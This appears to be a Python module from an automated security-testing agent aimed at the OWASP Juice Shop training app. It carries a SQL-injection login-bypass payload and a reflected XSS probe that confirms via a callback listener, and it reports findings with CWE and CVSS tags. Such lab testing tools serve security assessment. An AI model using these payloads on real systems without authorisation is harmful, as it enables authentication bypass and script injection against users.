"""
Web & session security module (SRS M02-02) for Juice Shop.
Covers: SQL-injection login bypass (verified by boolean diff) and
reflected/DOM XSS (verified by a headless-browser callback).
"""

from urllib.parse import quote

from agent.findings import Finding
from agent.modules.base import AttackModule, Context
from agent.verifier import verify_sqli_boolean
from agent.browser import verify_xss, xss_payload


class WebModule(AttackModule):
    name = "web"

    def probe(self, ctx: Context) -> list[Finding]:
        findings = []
        findings += self._sqli_login(ctx)
        if ctx.listener is not None:
            findings += self._xss_search(ctx)
        return findings

    def _sqli_login(self, ctx: Context) -> list[Finding]:
        login = f"{ctx.base_url}/rest/user/login"

        def send(_url):
            # the payload is carried in the JSON body, not the URL
            payload = send.current
            return ctx.client.post(login, json={"email": payload, "password": "x"})

        def attempt(payload):
            send.current = payload
            return send(login)

        # true vs false condition on the email field
        send.current = "' OR 1=1--"
        result = verify_sqli_boolean(
            lambda url: attempt("' OR 1=1--") if "TRUE" in url else attempt("' AND 1=2--"),
            lambda cond: cond,                      # cond is "TRUE" or "FALSE"
            "TRUE", "FALSE",
            baseline_marker='"token"',              # a JWT is returned on success
        )
        result.details["request"] = 'POST /rest/user/login {"email": "\' OR 1=1--", "password": "x"}'
        return [Finding(
            title="SQL injection in login bypasses authentication",
            module=self.name, target_asset=ctx.target_asset,
            cwe_id="CWE-89", stride_category="Elevation of Privilege",
            mitre_technique_id="T1190",
            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
            verification=result,
        )]

    def _xss_search(self, ctx: Context) -> list[Finding]:
        def inject(payload):
            return f"{ctx.base_url}/#/search?q={quote(payload)}"
        result = verify_xss(ctx.base_url, ctx.listener, inject)
        result.details["request"] = f"GET /#/search?q={xss_payload(ctx.listener.callback_url('TOKEN'))}"
        return [Finding(
            title="Reflected XSS in product search",
            module=self.name, target_asset=ctx.target_asset,
            cwe_id="CWE-79", stride_category="Tampering",
            mitre_technique_id="T1059.007",
            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
            verification=result,
        )]
